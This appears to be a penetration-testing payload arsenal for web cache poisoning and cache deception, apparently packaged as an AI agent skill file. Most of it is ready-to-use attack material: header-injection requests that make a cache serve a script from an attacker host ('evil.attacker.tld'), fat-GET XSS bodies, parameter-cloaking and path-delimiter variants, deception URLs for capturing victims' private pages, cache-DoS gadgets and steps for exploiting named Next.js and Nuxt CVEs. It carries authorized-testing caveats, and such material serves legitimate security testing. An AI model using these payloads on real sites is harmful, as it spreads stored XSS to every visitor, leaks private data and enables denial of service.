# Web Cache Poisoning & Deception Arsenal — `godmode-web-cache-poisoning`

Exhaustive unkeyed-input list, poisoning gadgets, and deception payloads. **Authorized testing only** — poisoning a shared cache affects **every** user; always cache-bust (`?cb=UNIQUE`), prove on a self-created key, document TTL, and purge. `SKILL.md` carries the curated subset.

---

## 1. Confirm the cache first

```bash
curl -sI 'https://target.example/?cb=1' | grep -iE 'age|x-cache|cf-cache-status|x-served-by|cache-control|vary|etag|x-cache-hits|cdn'
# Two identical requests: second shows Age>0 / X-Cache: HIT -> cacheable.
# Fingerprint the CDN (Cloudflare CF-Cache-Status, Fastly X-Served-By, Akamai X-Cache, Varnish Age/X-Varnish).
```

## 2. Unkeyed-input probe list (test each with a fresh cache-buster)

```text
# Host/URL-rewriting headers (most productive):
X-Forwarded-Host          X-Host                 X-Forwarded-Server
X-Forwarded-Scheme        X-Forwarded-Proto      X-Forwarded-Port
X-Original-URL            X-Rewrite-URL          X-Original-Host
X-Forwarded-For           Forwarded              X-HTTP-Host-Override
# Content/representation:
Accept-Language           Accept-Encoding        User-Agent        Cookie: <name>
# App-specific (Param Miner discovers these): custom headers, A/B flags, locale, feature toggles
```

Run Param Miner (Burp → *Guess headers / cookies / GET parameters*) **with its cache-buster enabled**. It injects a canary per candidate and flags any that change the response.

## 3. Reflected-host poisoning gadgets

```http
GET /en?cb=UNIQUE HTTP/1.1
Host: target.example
X-Forwarded-Host: evil.attacker.tld
```

Look for the unkeyed value reflected into:

```text
<script src="//evil.attacker.tld/x.js">        -> stored XSS for every cache hitter
<link rel="stylesheet" href="//evil...">        -> resource hijack
<link rel="canonical" href="//evil...">          -> SEO / client redirect
<meta http-equiv="refresh" content="0;url=//evil">
Location: https://evil.attacker.tld/...          -> redirect poisoning
<base href="//evil...">                           -> rewrites every relative URL
data in a JSON/JS blob consumed by the page
```

## 4. Scheme/protocol gadgets

```http
X-Forwarded-Scheme: http
X-Forwarded-Proto: http
```

```text
# Can force an insecure redirect loop (DoS) or a protocol-relative resource load.
# Combine with X-Forwarded-Host for a full off-site resource import.
```

## 5. Cache DoS gadgets (illegal/oversized values cached)

```text
- Oversized header value -> origin returns 400/500 -> error response cached for the key -> DoS.
- Illegal method/encoding that the origin errors on but the cache stores.
- Header the app reflects into a size-limited buffer -> 500 cached.
# CPDoS (Cache-Poisoned Denial of Service): HHO (Header Oversize), HMC (Header Meta Characters),
#   HMO (Method Override). Keep these on a self-created key; a real-key DoS is destructive.
```

## 6. Fat GET

```http
GET /?param=benign&cb=UNIQUE HTTP/1.1
Host: target.example
Content-Length: 45

param=<script>alert(document.domain)</script>
```

Cache keys on `param=benign` (URL); app reads the body value → poisoned entry under a benign-looking key. Requires a stack that reads GET bodies.

## 7. Parameter cloaking

```http
GET /?utm=1;callback=malicious&cb=UNIQUE HTTP/1.1
Host: target.example
```

```text
# Delimiter the cache ignores but the app parses:
;  (Rails/Rack)        %3b (encoded ;)       duplicate &param       %26-encoded &
# Cache keys the "clean" URL; app honors the cloaked parameter. Pairs with godmode-parameter-pollution.
```

## 8. Cache-key normalization / delimiter confusion (Gotta cache 'em all, 2024)

```text
/path%2f%2e%2e%2fstatic/style.css     # cache sees a static path, origin serves /path
/profile;.css                          # ';' delimiter the origin ignores, cache treats as static
/profile%00.css   /profile#.css        # encoded/null/fragment delimiter confusion
/profile%09.css   /profile%20.css      # tab/space
/..%2f..%2fadmin                       # traversal normalized differently cache vs origin
/%2e/profile                           # dot-segment normalization gap
```

Probe by diffing delimiter/traversal variants against a baseline; a divergence between cache key and origin resource is the bug (enables both poisoning and deception).

## 9. Cache deception (store a victim's private page)

```text
https://target.example/account/settings/nonexistent.css
https://target.example/account/settings;.css
https://target.example/account/settings%0a.css
https://target.example/account/settings%2f%2e%2e%2fstatic/x.js
https://target.example/account/settings?x=1.css
# Origin ignores the suffix and serves the authenticated page; the cache stores it under the
# attacker-fetchable key. Lure an authenticated victim -> fetch the same URL -> get their data.
# Prove with YOUR OWN two accounts only.
```

Common cache rules that enable it: cache by extension (`*.css`, `*.js`, `*.png`), by static path prefix (`/static/*`, `/assets/*`), or by a "no query string" rule.

## 10. Framework-specific (modern meta-frameworks)

```text
Next.js CVE-2024-46982 (>= 13.5.1 < 13.5.7, >= 14.0.0 < 14.2.10; Pages Router, non-dynamic
  getServerSideProps routes; not App Router, not Vercel-hosted). Request header x-now-route-matches makes
  the SSR route pass the internal isSSG check -> Next.js caches it and answers
  Cache-Control: s-maxage=1, stale-while-revalidate. Add the __nextDataReq query param -> JSON pageProps cached for the
  HTML route (DoS); a getServerSideProps-reflected value (User-Agent, locale) is later served as text/html
  (stored XSS). Probe on a cache-busted URL, then fetch the clean key and compare.
  Sources: GHSA-gp8f-8m3g-qvj9 (2024-09-17); zhero "the stale elixir" (2025-01-21).
RSC / React Server Components: poisoned RSC payloads / flight data cached under a shared key (godmode-nextjs-rsc).
Nuxt CVE-2025-27415 (>= 3.0.0 < 3.16.0): GET /?/_payload.json renders the page payload as JSON; a CDN
  that ignores the query string caches it for the page (DoS). Source: GHSA-jvhm-gjrh-3h93 (2025-03-19).
Storage response overrides (S3 GetObject response-* / Wasabi response- headers) left out of a Varnish
  cache key -> overridden response (e.g. inline text/html) cached for the asset URL.
  Source: Fedotkin, "Pwned as intended", 2026-12-12; see godmode-edge-misconfiguration.
Range lead: Range: bytes=0-0,1-1 answered 200 (not 206) on a cached asset -> check whether the clean key
  serves that body. Source: Kettle, HTTP Terminator paper, 2026-08-05.
Vary gaps: response varies on Accept/Accept-Language/custom header the CDN doesn't key.
```

## 11. Internal cache entanglement (2020)

```text
Beyond the HTTP cache: resource-import caches, fragment caches, key-normalization gaps inside the
app. Find dynamically-generated content cached under a flawed internal key (locale, A/B flag,
tenant) with a reflection into it. Param Miner can miss these; diff responses across key dimensions.
```

## 12. Safe-PoC checklist

```text
- Cache-bust every probe; prove on a UNIQUE key you created (your cb= value).
- Benign marker only: alert(document.domain) at a sink you control, or a redirect to a benign host.
- Deception: demonstrate with YOUR account A (authenticated) + account B/unauth fetch; show A's data.
- Record TTL + purge method; purge the entry immediately after proving.
```
